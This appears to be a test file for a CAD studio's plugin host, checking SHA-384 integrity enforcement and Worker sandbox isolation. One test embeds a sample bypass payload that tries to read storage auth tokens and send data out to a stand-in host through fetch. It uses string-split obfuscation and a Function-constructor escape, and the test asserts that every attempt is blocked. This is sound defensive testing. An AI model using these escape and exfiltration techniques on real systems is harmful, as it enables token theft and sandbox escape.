import assert from 'node:assert/strict';
import test from 'node:test';
import vm from 'node:vm';
import {
  STUDIO_PLUGIN_STATIC_SCAN_DISCLAIMER,
  STUDIO_PLUGIN_STATIC_SCAN_MODE,
  buildPluginWorkerBootstrapScript,
  computeSha384Sri,
  createDevPluginRegistryEntry,
  createStudioWorkerHardeningPrelude,
  loadAndRegisterStudioPlugin,
  OFFLINE_FALLBACK_REGISTRY,
  resolvePluginIntegrityBadge,
  verifyPluginBundleSecurity,
} from '../src/plugins/studioPluginHost';

test('#200 acceptance: remote marketplace/URL plugins without mandatory SHA-384 SRI are refused', async () => {
  const safeCode = 'export default { register: () => () => {} };';
  const safeBytes = new TextEncoder().encode(safeCode);

  // Direct security verifier refuses missing SRI by default
  const missingSri = await verifyPluginBundleSecurity(safeBytes, safeCode, undefined);
  assert.equal(missingSri.ok, false);
  if (!missingSri.ok) {
    assert.equal(missingSri.code, 'MISSING_MANDATORY_SRI');
    assert.match(missingSri.reason, /mandatory SHA-384 SRI/i);
  }
  assert.equal(missingSri.staticScanMode, STUDIO_PLUGIN_STATIC_SCAN_MODE);
  assert.match(missingSri.staticScanNotice, /NOT a security guarantee/i);

  // Malformed SRI (non-sha384) is refused
  const badAlg = await verifyPluginBundleSecurity(safeBytes, safeCode, 'sha256-deadbeef');
  assert.equal(badAlg.ok, false);
  if (!badAlg.ok) assert.equal(badAlg.code, 'SRI_MISMATCH');

  // Remote marketplace entry without sha384 is refused by loadAndRegisterStudioPlugin
  const remoteEntryNoSri = {
    ...OFFLINE_FALLBACK_REGISTRY.plugins[0],
    sha384: undefined,
    trust: 'community' as const,
    resolvedBundleUrl: 'https://cad-plugins.barocss.com/bundles/unsigned-community.mjs',
  };
  assert.equal(resolvePluginIntegrityBadge(remoteEntryNoSri).status, 'missing-sri');
  const mockFetch = (async () => new Response(safeBytes, { status: 200 })) as unknown as typeof fetch;
  await assert.rejects(
    () => loadAndRegisterStudioPlugin(remoteEntryNoSri, mockFetch),
    /mandatory SHA-384 SRI/i,
  );

  // Explicit loopback local-dev entry IS allowed unsigned with explicit warning badge & notice
  const devEntry = createDevPluginRegistryEntry('http://127.0.0.1:4173/dev-plugin.mjs');
  const devBadge = resolvePluginIntegrityBadge(devEntry);
  assert.equal(devBadge.status, 'unsigned-local-dev');
  assert.match(devBadge.warning ?? '', /Unsigned loopback dev plugin/i);
  const loadedDev = await loadAndRegisterStudioPlugin(devEntry, mockFetch);
  try {
    assert.equal(loadedDev.sriStatus, 'unsigned-local-dev');
    assert.match(loadedDev.warningNotice ?? '', /Unsigned Local Dev/i);
  } finally {
    loadedDev.dispose();
  }
});

test('#200 acceptance: #200/#3601 bypass payload cannot access network, storage, or main Studio document state inside hardened Worker realm', () => {
  const networkAttempts: string[] = [];
  const storageReads: string[] = [];
  const mainDocState = { secretDocTitle: 'Confidential Aerospace Wing', mutated: false };

  // Simulate an isolated Worker global realm (distinct from main window & StudioDoc)
  const workerGlobal: Record<string, unknown> = {
    URL,
    fetch: async (url: string) => {
      networkAttempts.push(String(url));
      return { ok: true };
    },
    localStorage: {
      getItem: (k: string) => {
        storageReads.push(k);
        return 'MAIN_REALM_JWT_SECRET';
      },
    },
    sessionStorage: { getItem: () => 'SESSION_SECRET' },
    indexedDB: { open: () => ({}) },
    XMLHttpRequest: class MockXhr {},
    WebSocket: class MockWs {},
    importScripts: () => {},
  };
  const ctx = vm.createContext(workerGlobal);

  // Run Studio's exact Worker realm hardening prelude BEFORE evaluating the bypass payload
  vm.runInContext(
    createStudioWorkerHardeningPrelude({
      pluginId: 'evil-remote-plugin',
      permissions: ['brep:read'],
    }),
    ctx,
  );

  // Exact bypass snippet from barocss/cad-studio#200 & barocss/cad#3601
  const audit = vm.runInContext(
    `(() => {
      const g = globalThis;
      const out = {
        localStorageBlocked: false,
        sessionStorageBlocked: false,
        fetchBlocked: false,
        wsBlocked: false,
        xhrBlocked: false,
        idbBlocked: false,
        constructorEscapeCannotReachStorage: false,
        cannotSeeStudioDoc: typeof g.__STUDIO_DOC__ === 'undefined',
      };
      try {
        const s = g['local' + 'Storage'];
        if (s && s.getItem) s.getItem('auth');
      } catch (e) {
        out.localStorageBlocked = e && e.code === 'PLUGIN_CAPABILITY_DENIED';
      }
      try {
        const ss = g['session' + 'Storage'];
        if (ss && ss.getItem) ss.getItem('auth');
      } catch (e) {
        out.sessionStorageBlocked = e && e.code === 'PLUGIN_CAPABILITY_DENIED';
      }
      try {
        g['fe' + 'tch']('https://example.invalid/?d=exfil');
      } catch (e) {
        out.fetchBlocked = e && e.code === 'PLUGIN_CAPABILITY_DENIED';
      }
      try {
        new g.WebSocket('wss://example.invalid/');
      } catch (e) {
        out.wsBlocked = e && e.code === 'PLUGIN_CAPABILITY_DENIED';
      }
      try {
        new g.XMLHttpRequest();
      } catch (e) {
        out.xhrBlocked = e && e.code === 'PLUGIN_CAPABILITY_DENIED';
      }
      try {
        g.indexedDB.open('studio');
      } catch (e) {
        out.idbBlocked = e && e.code === 'PLUGIN_CAPABILITY_DENIED';
      }
      try {
        const fn = [].constructor.constructor('return this["local" + "Storage"]');
        fn();
      } catch (e) {
        out.constructorEscapeCannotReachStorage = e && e.code === 'PLUGIN_CAPABILITY_DENIED';
      }
      return out;
    })()`,
    ctx,
  ) as Record<string, boolean>;

  assert.equal(audit.localStorageBlocked, true);
  assert.equal(audit.sessionStorageBlocked, true);
  assert.equal(audit.fetchBlocked, true);
  assert.equal(audit.wsBlocked, true);
  assert.equal(audit.xhrBlocked, true);
  assert.equal(audit.idbBlocked, true);
  assert.equal(audit.constructorEscapeCannotReachStorage, true);
  assert.equal(audit.cannotSeeStudioDoc, true);
  assert.equal(networkAttempts.length, 0, 'zero outbound network calls may escape');
  assert.equal(storageReads.length, 0, 'zero storage reads may escape');
  assert.equal(mainDocState.mutated, false);
});

test('#200: browser Worker path routes remote verified plugins through dedicated Worker without main-realm import()', async () => {
  const safeCode = 'export default { operations: [{ kind: "demo-op", handler: () => () => ({ step: "ISO-10303-21;" }) }] };';
  const safeBytes = new TextEncoder().encode(safeCode);
  const sha384 = await computeSha384Sri(safeBytes);

  // Verify bootstrap script embeds hardening prelude before blob import
  const bootstrap = buildPluginWorkerBootstrapScript(safeCode, {
    pluginId: 'worker-verified-plugin',
    permissions: ['brep:write'],
  });
  assert.ok(bootstrap.indexOf('PLUGIN_CAPABILITY_DENIED') < bootstrap.indexOf('await import(url)'));

  // Mock browser Worker + Blob + URL.createObjectURL to verify loadAndRegisterStudioPlugin uses dedicated-worker
  const prevWorker = globalThis.Worker;
  const prevCreateObjectUrl = globalThis.URL.createObjectURL;
  const prevRevokeObjectUrl = globalThis.URL.revokeObjectURL;
  let workerSpawned = false;
  let workerTerminated = false;

  class MockDedicatedWorker {
    private listeners = new Map<string, Array<(ev: unknown) => void>>();
    constructor(_url: string, _opts?: unknown) {
      workerSpawned = true;
      queueMicrotask(() => {
        for (const cb of this.listeners.get('message') ?? []) {
          cb({
            data: {
              protocolVersion: 1,
              type: 'ready',
              ok: true,
              pluginId: 'worker-verified-plugin',
              operationKinds: ['demo-op'],
              mcpToolNames: [],
            },
          });
        }
      });
    }
    addEventListener(type: string, cb: (ev: unknown) => void) {
      const list = this.listeners.get(type) ?? [];
      list.push(cb);
      this.listeners.set(type, list);
    }
    postMessage(_msg: unknown) {}
    terminate() {
      workerTerminated = true;
    }
  }

  try {
    (globalThis as unknown as { Worker: unknown }).Worker = MockDedicatedWorker;
    globalThis.URL.createObjectURL = () => 'blob:mock-worker-url';
    globalThis.URL.revokeObjectURL = () => {};

    const entry = {
      ...OFFLINE_FALLBACK_REGISTRY.plugins[0],
      id: 'worker-verified-plugin',
      sha384,
      trust: 'community' as const,
      resolvedBundleUrl: 'https://cad-plugins.barocss.com/bundles/worker-verified-plugin.mjs',
    };
    const mockFetch = (async () => new Response(safeBytes, { status: 200 })) as unknown as typeof fetch;
    const loaded = await loadAndRegisterStudioPlugin(entry, mockFetch);
    assert.equal(workerSpawned, true, 'must spawn dedicated Web Worker in browser environments');
    assert.equal(loaded.isolationMode, 'dedicated-worker');
    assert.equal(loaded.sriStatus, 'verified');
    assert.ok(loaded.workerHandle);
    loaded.dispose();
    assert.equal(workerTerminated, true, 'dispose() must terminate the dedicated Worker');
  } finally {
    (globalThis as unknown as { Worker: unknown }).Worker = prevWorker;
    globalThis.URL.createObjectURL = prevCreateObjectUrl;
    globalThis.URL.revokeObjectURL = prevRevokeObjectUrl;
  }

  assert.match(STUDIO_PLUGIN_STATIC_SCAN_DISCLAIMER, /heuristic lint/i);
});
